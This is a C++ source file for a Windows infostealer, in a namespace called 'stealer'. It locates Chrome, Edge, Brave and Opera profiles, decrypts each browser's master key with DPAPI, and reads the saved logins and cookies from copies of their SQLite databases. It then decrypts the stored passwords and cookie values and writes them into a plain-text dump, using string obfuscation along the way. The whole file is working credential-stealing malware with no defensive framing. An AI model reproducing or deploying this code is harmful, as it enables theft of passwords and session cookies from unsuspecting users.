#include "browser.hpp"
#include "../util/crypto.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <sqlite3.h>
#include <nlohmann/json.hpp>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <set>

using json = nlohmann::json;
namespace fs = std::filesystem;

namespace stealer {

struct ChromiumProfile {
    std::string name, local_state_rel, user_data_rel;
};

static const std::vector<ChromiumProfile> PROFILES = {
    {"Chrome", "Google\\Chrome\\User Data\\Local State",        "Google\\Chrome\\User Data"},
    {"Edge",   "Microsoft\\Edge\\User Data\\Local State",       "Microsoft\\Edge\\User Data"},
    {"Brave",  "BraveSoftware\\Brave-Browser\\User Data\\Local State",
               "BraveSoftware\\Brave-Browser\\User Data"},
    {"Opera",  "Opera Software\\Opera Stable\\Local State",     "Opera Software\\Opera Stable"},
};

static std::string get_lad() {
    char b[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, b);
    return b;
}

static std::vector<uint8_t> b64_decode(const std::string& in) {
    static const std::string chars =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::vector<uint8_t> out;
    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (c == '=') break;
        int pos = chars.find(c);
        if (pos == (int)std::string::npos) continue;
        val = (val << 6) + pos; valb += 6;
        if (valb >= 0) { out.push_back((val >> valb) & 0xFF); valb -= 8; }
    }
    return out;
}

static std::vector<uint8_t> get_master_key(const fs::path& ls) {
    std::ifstream f(ls);
    if (!f) return {};
    std::string c((std::istreambuf_iterator<char>(f)), {});
    auto j = json::parse(c, nullptr, false);
    if (j.is_discarded()) return {};
    std::string b64 = j["os_crypt"]["encrypted_key"].get<std::string>();
    auto raw = b64_decode(b64);
    if (raw.size() < 5) return {};
    std::vector<uint8_t> enc(raw.begin() + 5, raw.end());
    return cr::decrypt_dpapi(enc);
}

static fs::path copy_db(const fs::path& src) {
    fs::path tmp = fs::temp_directory_path() /
                   (std::to_string(GetTickCount64()) + XS(".db"));
    std::error_code ec;
    fs::copy_file(src, tmp, fs::copy_options::overwrite_existing, ec);
    return ec ? fs::path{} : tmp;
}

static std::vector<Credential> get_logins(const fs::path& dir,
                                           const std::vector<uint8_t>& key) {
    std::vector<Credential> out;
    fs::path db = dir / XS("Login Data");
    if (!fs::exists(db)) return out;
    fs::path tmp = copy_db(db);
    if (tmp.empty()) return out;
    sqlite3* h; if (sqlite3_open(tmp.string().c_str(), &h) != SQLITE_OK) { fs::remove(tmp); return out; }
    sqlite3_stmt* s;
    if (sqlite3_prepare_v2(h, "SELECT origin_url,username_value,password_value FROM logins", -1, &s, nullptr) == SQLITE_OK) {
        while (sqlite3_step(s) == SQLITE_ROW) {
            auto u = reinterpret_cast<const char*>(sqlite3_column_text(s, 0));
            auto n = reinterpret_cast<const char*>(sqlite3_column_text(s, 1));
            const void* b = sqlite3_column_blob(s, 2);
            int bl = sqlite3_column_bytes(s, 2);
            if (!u || !n || !b || !bl) continue;
            std::vector<uint8_t> enc(static_cast<const uint8_t*>(b),
                                     static_cast<const uint8_t*>(b) + bl);
            std::string pw = cr::decrypt_chromium_value(key, enc);
            if (!pw.empty()) out.push_back({u, n, pw});
        }
        sqlite3_finalize(s);
    }
    sqlite3_close(h); fs::remove(tmp);
    return out;
}

static std::vector<Cookie> get_cookies(const fs::path& dir,
                                        const std::vector<uint8_t>& key) {
    std::vector<Cookie> out;
    fs::path db = dir / XS("Network") / XS("Cookies");
    if (!fs::exists(db)) db = dir / XS("Cookies");
    if (!fs::exists(db)) return out;
    fs::path tmp = copy_db(db);
    if (tmp.empty()) return out;
    sqlite3* h; if (sqlite3_open(tmp.string().c_str(), &h) != SQLITE_OK) { fs::remove(tmp); return out; }
    sqlite3_stmt* s;
    if (sqlite3_prepare_v2(h, "SELECT host_key,name,encrypted_value,is_secure,expires_utc FROM cookies", -1, &s, nullptr) == SQLITE_OK) {
        while (sqlite3_step(s) == SQLITE_ROW) {
            auto host = reinterpret_cast<const char*>(sqlite3_column_text(s, 0));
            auto name = reinterpret_cast<const char*>(sqlite3_column_text(s, 1));
            const void* b = sqlite3_column_blob(s, 2);
            int bl = sqlite3_column_bytes(s, 2);
            if (!host || !name || !b || !bl) continue;
            std::vector<uint8_t> enc(static_cast<const uint8_t*>(b),
                                     static_cast<const uint8_t*>(b) + bl);
            Cookie ck;
            ck.host = host; ck.name = name;
            ck.is_secure = sqlite3_column_int(s, 3) != 0;
            ck.expires = static_cast<double>(sqlite3_column_int64(s, 4));
            ck.value = cr::decrypt_chromium_value(key, enc);
            out.push_back(std::move(ck));
        }
        sqlite3_finalize(s);
    }
    sqlite3_close(h); fs::remove(tmp);
    return out;
}

std::vector<BrowserData> steal_all_browsers() {
    std::vector<BrowserData> res;
    std::string lad = get_lad();
    for (auto& p : PROFILES) {
        fs::path ls = fs::path(lad) / p.local_state_rel;
        fs::path ud = fs::path(lad) / p.user_data_rel;
        if (!fs::exists(ls) || !fs::exists(ud)) continue;
        auto key = get_master_key(ls);
        if (key.empty()) continue;
        BrowserData bd; bd.browser_name = p.name;
        for (auto& e : fs::directory_iterator(ud)) {
            if (!e.is_directory()) continue;
            std::string dn = e.path().filename().string();
            if (dn != "Default" && dn.find("Profile") == std::string::npos) continue;
            for (auto& c : get_logins(e.path(), key))  bd.credentials.push_back(c);
            for (auto& c : get_cookies(e.path(), key)) bd.cookies.push_back(c);
        }
        if (!bd.credentials.empty() || !bd.cookies.empty())
            res.push_back(std::move(bd));
    }
    return res;
}

std::string export_browser_data(const std::vector<BrowserData>& data) {
    std::ostringstream ss;
    for (auto& bd : data) {
        ss << "=== " << bd.browser_name << " ===\n";
        ss << "--- Credentials (" << bd.credentials.size() << ") ---\n";
        for (auto& c : bd.credentials)
            ss << "URL: " << c.url << "\nUser: " << c.username << "\nPass: " << c.password << "\n\n";
        ss << "--- Cookies (" << bd.cookies.size() << ") ---\n";
        for (auto& c : bd.cookies)
            ss << c.host << " | " << c.name << " = " << c.value << "\n";
        ss << "\n";
    }
    return ss.str();
}

} // namespace stealer